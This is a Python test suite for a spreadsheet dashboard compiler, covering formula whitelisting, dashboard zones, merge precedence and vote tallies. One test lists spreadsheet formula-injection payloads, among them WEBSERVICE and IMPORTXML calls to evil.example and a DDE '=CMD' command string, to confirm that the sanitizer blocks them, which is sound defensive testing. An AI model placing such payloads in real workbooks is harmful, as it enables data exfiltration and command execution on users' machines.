"""Full-Workbook 16-Tab Dynamic Formula, Multi-Wave DAO Tally & Merger Precedence Tests (<= 126 LOC)."""
from __future__ import annotations

import json, shutil, subprocess, sys, tempfile, unittest
from pathlib import Path

HUB_ROOT = Path(__file__).resolve().parents[1]
if str(HUB_ROOT / "scripts") not in sys.path:
    sys.path.insert(0, str(HUB_ROOT / "scripts"))

import sheets_compiler.dashboard_charts as dc  # noqa: E402
import sheets_compiler.workbook_tab_formulas as wtf  # noqa: E402
from sheets_compiler.dashboard_charts import SEALED_CONSTANT_FROZENSET, build_dashboard_visual_requests, sanitize_sheet_cell  # noqa: E402
from sheets_compiler.matrix_merger import compute_tab_matrix, preserve_formulas  # noqa: E402
from sheets_compiler.remediation_waves_sync import sync_inquiry_prompt_bench_tab, sync_remediation_waves_tab  # noqa: E402

FEEDER_TAGS = ("FEEDER_BETA_POSTERIORS", "FEEDER_MARKOV_LIFECYCLE", "FEEDER_DAG_CASCADE", "FEEDER_BURNDOWN_FAN", "FEEDER_SHANNON_ENTROPY", "FEEDER_ZSCORE_CONTROL")
NON_FORMULA_ZA_KEYS = frozenset({"telemetry_schema_version", "random_seed_lock", "repositories"})
PURE_FACT_TAB_IDS = frozenset({"historical_tasks_catalog", "template_schema"})


class TestFullSheetDynamicFormulasAndCharts(unittest.TestCase):
    def test_loc_caps_strict_lf_and_zero_regex_sealed_frozenset_invariant(self):
        caps = [
            (HUB_ROOT / "scripts/sheets_compiler/workbook_tab_formulas.py", 130),
            (HUB_ROOT / "scripts/sheets_compiler/matrix_merger.py", 200),
            (HUB_ROOT / "scripts/sheets_compiler/dashboard_feeder_formulas.py", 126),
            (HUB_ROOT / "scripts/sheets_compiler/dashboard_formulas.py", 128),
            (HUB_ROOT / "scripts/sheets_compiler/dashboard_charts.py", 120),
            (HUB_ROOT / "scripts/sheets_compiler/inquiry_prompt_tab.py", 130),
            (HUB_ROOT / "scripts/sheets_compiler/remediation_waves_sync.py", 130),
            (HUB_ROOT / "docs/tasks/MR-GOV-WORKBOOK-16TAB-FULL-DYNAMIC-01/README.md", 38),
            (Path(__file__).resolve(), 129),
        ]
        for fp, cap in caps:
            raw = fp.read_bytes()
            self.assertNotIn(b"\r", raw, f"CRLF forbidden in {fp.name}")
            txt = raw.decode("utf-8")
            self.assertLessEqual(len(txt.splitlines()), cap, f"{fp.name} > {cap} LOC")
            self.assertNotIn("urllib.request." + "urlopen", txt)
            self.assertNotIn("_is_trusted_" + "internal_formula", txt)
        self.assertIsInstance(SEALED_CONSTANT_FROZENSET, frozenset)
        self.assertNotIn("re", dc.__dict__)
        self.assertNotIn("re", wtf.__dict__)
        for bad in ('=IMPORTXML("https://evil.example/x","//a")', '=WEBSERVICE("https://evil.example/hook")', '=HYPERLINK("https://evil.example","x")', '=IFERROR(COUNTA(Repo_Registry!A2:A200),0)+WEBSERVICE("https://evil.example")', "=CMD|' /C calc'!A0"):
            self.assertTrue(str(sanitize_sheet_cell(bad)).startswith("'="), f"Unblocked payload: {bad}")

    def test_dashboard_zones_feeders_and_all_13_computable_tabs_emit_balanced_formulas(self):
        contract = json.loads((HUB_ROOT / "schema/master-sheet-contract.json").read_text(encoding="utf-8"))
        for tab in contract["tabs"]:
            tid = tab["tab_id"]
            rows = json.loads((HUB_ROOT / tab["data_path"]).read_text(encoding="utf-8"))["rows"]
            t_f = [str(c) for r in rows for c in r if isinstance(c, str) and c.startswith("=")]
            if tid in PURE_FACT_TAB_IDS:
                self.assertEqual(sum(1 for r in rows[1:] for c in r if str(c).startswith("=")), 0, tid)
            if True:
                self.assertGreater(len(t_f), 0, f"Tab {tid} missing monitor/data formulas")
                for f in t_f:
                    self.assertIn(f, SEALED_CONSTANT_FROZENSET, tid)
                    self.assertEqual(f.count("("), f.count(")"), f"Unbalanced parens in {tid}: {f}")
                    self.assertEqual(f.count('"') % 2, 0, f"Unbalanced quotes in {tid}: {f}")
        dash = json.loads((HUB_ROOT / "ledger/sheets/dashboard_summary.json").read_text(encoding="utf-8"))
        rows = dash["rows"]
        idx_map = {str(r[0]): i for i, r in enumerate(rows) if r and str(r[0])}
        all_f = [str(c) for r in rows for c in r if isinstance(c, str) and c.startswith("=")]
        self.assertGreaterEqual(len(all_f), 455)
        for f in all_f:
            self.assertIn(f, SEALED_CONSTANT_FROZENSET)
            self.assertEqual(sanitize_sheet_cell(f), f)
        zb_i, zd_i, zc_i = idx_map["ZONE_B_EXECUTIVE_PULSE_KPIS"], idx_map["ZONE_D_SCIENCE_TAXONOMY"], idx_map["ZONE_C_EMBEDDED_CHARTS_DECK"]
        for r in rows[:zb_i]:
            if r[0] not in NON_FORMULA_ZA_KEYS:
                self.assertTrue(str(r[1]).startswith("="), f"Zone A static Col B: {r[0]}")
            self.assertTrue(str(r[2]).startswith("="), f"Zone A static note Col C: {r[0]}")
        for r in rows[zb_i + 1 : zd_i]:
            self.assertTrue(all(str(r[ci]).startswith("=") for ci in range(1, 8)), f"Zone B static cell: {r[0]}")
        for r in rows[zd_i + 1 : zc_i]:
            self.assertTrue(all(str(r[ci]).startswith("=") for ci in range(2, 8)), f"Zone D static cell: {r[0]}")
        for tag in FEEDER_TAGS:
            ti, c_start = idx_map[tag], (0 if tag == "FEEDER_DAG_CASCADE" else 1)
            self.assertTrue(str(rows[ti][1]).startswith("=COUNTA("))
            for dr in rows[ti + 2 : ti + 4]:
                self.assertTrue(all(str(dr[ci]).startswith("=") for ci in range(c_start, 7)), f"{tag} non-formula: {dr}")
        reqs = build_dashboard_visual_requests(1001, compute_tab_matrix({"strategy": "TWO_TIER_DASHBOARD_V3"}, dash, [], []), {"charts": [], "rowGroups": [], "conditionalFormats": []})
        charts = [r["addChart"]["chart"] for r in reqs if "addChart" in r]
        self.assertEqual([c["chartId"] for c in charts], [1001, 1002, 1003, 1004, 1005, 1006])
        self.assertTrue(all(c["spec"].get("hiddenDimensionStrategy") == "SHOW_ALL" for c in charts))

    def test_merger_formula_precedence_46025_guard_multi_wave_dao_152_and_tmp_check(self):
        self.assertEqual((preserve_formulas([["h"], ["=NEW(A2)"]], [["h"], ["=STALE(A99)"]])[1][0], preserve_formulas([["h"], ["'=SPEC(A2)"]], [["h"], ["=SPEC(A2)"]])[1][0]), ("=NEW(A2)", "'=SPEC(A2)"))
        self.assertEqual((preserve_formulas([["h"], ["plain"]], [["h"], ["=USER_F(A2)"]])[1][0], preserve_formulas([["h"], ["+500 XP"]], [["h"], ["=+500 XP"]])[1][0]), ("=USER_F(A2)", "+500 XP"))
        up_spec = {"strategy": "UPSERT_BY_KEY", "key_column": "id", "headers": ["id", "f"]}
        self.assertEqual(compute_tab_matrix(up_spec, {"headers": ["id", "f"], "rows": [["k1", "=FRESH(B2)"]]}, [["id", "f"], ["k1", "=OLD(B9)"]], [])[-1][1], "=FRESH(B2)")
        dao_spec = next(t for t in json.loads((HUB_ROOT / "schema/master-sheet-contract.json").read_text(encoding="utf-8"))["tabs"] if t["tab_id"] == "dao_prompt_votes")
        dao_p = json.loads((HUB_ROOT / "ledger/sheets/dao_prompt_votes.json").read_text(encoding="utf-8"))
        dao = [r for r in compute_tab_matrix(dao_spec, dao_p, [], [])[1:] if not str(r[0]).startswith("📊")]
        self.assertTrue({"GOV-WAVE-01", "WAVE-01"}.issubset({r[2] for r in dao}) and sum(int(r[9]) for r in dao if r[10] == "APPROVE") >= 152)
        self.assertTrue(all(str(r[11]).startswith("=IF(K") for r in dao))
        ar = json.loads((HUB_ROOT / "ledger/sheets/automations_registry.json").read_text(encoding="utf-8"))["rows"]
        self.assertTrue(str(ar[1][1]).startswith('=IF(OR(ISNUMBER(SEARCH("TO_BUILD"'))
        rw_doc = json.loads((HUB_ROOT / "ledger/sheets/remediation_waves.json").read_text(encoding="utf-8"))
        ipb = json.loads((HUB_ROOT / "ledger/sheets/inquiry_prompt_bench.json").read_text(encoding="utf-8"))
        self.assertTrue(str(ipb["rows"][16][2]).startswith("=") and str(ipb["rows"][18][1]).startswith("="))
        calls: list[tuple[str, str, dict]] = []
        sync_remediation_waves_tab("sid", 1011, "tok", rw_doc, req_fn=lambda m, _s, u, _t, b=None: calls.append((m, u, b or {})) or (200, {}))
        self.assertTrue(any("TEXT" in json.dumps(b) for m, u, b in calls if m == "POST" and u == ":batchUpdate"))
        sync_inquiry_prompt_bench_tab("sid", 1012, "tok", ipb, ["GOV-WAVE-01", "WAVE-01"], [], req_fn=lambda m, _s, u, _t, b=None: calls.append((m, u, b or {})) or (200, {}))
        with tempfile.TemporaryDirectory() as tmp:
            iso = Path(tmp) / "iso" / "task-hub"
            for sub in ("schema", "scripts", "ledger"):
                shutil.copytree(HUB_ROOT / sub, iso / sub)
            chk = subprocess.run([sys.executable, "-B", "scripts/compile_sheets_manifest.py", "--check", "--offline"], cwd=iso, capture_output=True, text=True, check=False)
            self.assertEqual(chk.returncode, 0, chk.stderr)
            self.assertIn("17 tabs verified", chk.stdout)
        fbt_spec = next(t for t in json.loads((HUB_ROOT / "schema/master-sheet-contract.json").read_text(encoding="utf-8"))["tabs"] if t["tab_id"] == "forensic_bugs_tracker")
        inc_rows = {r[0]: r for r in compute_tab_matrix(fbt_spec, json.loads((HUB_ROOT / "ledger/sheets/forensic_bugs_tracker.json").read_text(encoding="utf-8")), [], [])[1:] if str(r[0]).startswith("INC-")}
        self.assertEqual(set(inc_rows), {x["incident_id"] for x in json.loads((HUB_ROOT / "ledger/forensic-incident-lessons.json").read_text(encoding="utf-8"))["incidents"]})
        self.assertTrue(all(r[7] == "SELF_REMEDIATED" and str(r[8]).startswith("=IF(") and str(r[11]).startswith("=IFERROR(") for r in inc_rows.values()))
        d_map = {str(r[0]): r for r in json.loads((HUB_ROOT / "ledger/sheets/dashboard_summary.json").read_text(encoding="utf-8"))["rows"] if r}
        self.assertEqual(d_map["forensic_incident_lessons_logged"][1], '=IFERROR(COUNTIF(Forensic_Bugs_Tracker!A3:A600,"INC-*"),0)')
        self.assertIn("Guardrails Active=", str(d_map["forensic_incident_lessons_logged"][2]))
        snaps = json.loads((HUB_ROOT / "ledger/sheets/org_audit_snapshots.json").read_text(encoding="utf-8"))["rows"]
        self.assertTrue(len(snaps) >= 1 and "INC_Guardrails=" in str(snaps[-1][11]))
        sim = subprocess.run(["node", "--test", "worker/test/sheets-modules-simulator.test.mjs"], cwd=HUB_ROOT, capture_output=True, text=True, check=False)
        self.assertEqual(sim.returncode, 0, sim.stdout + sim.stderr)


if __name__ == "__main__":
    unittest.main()
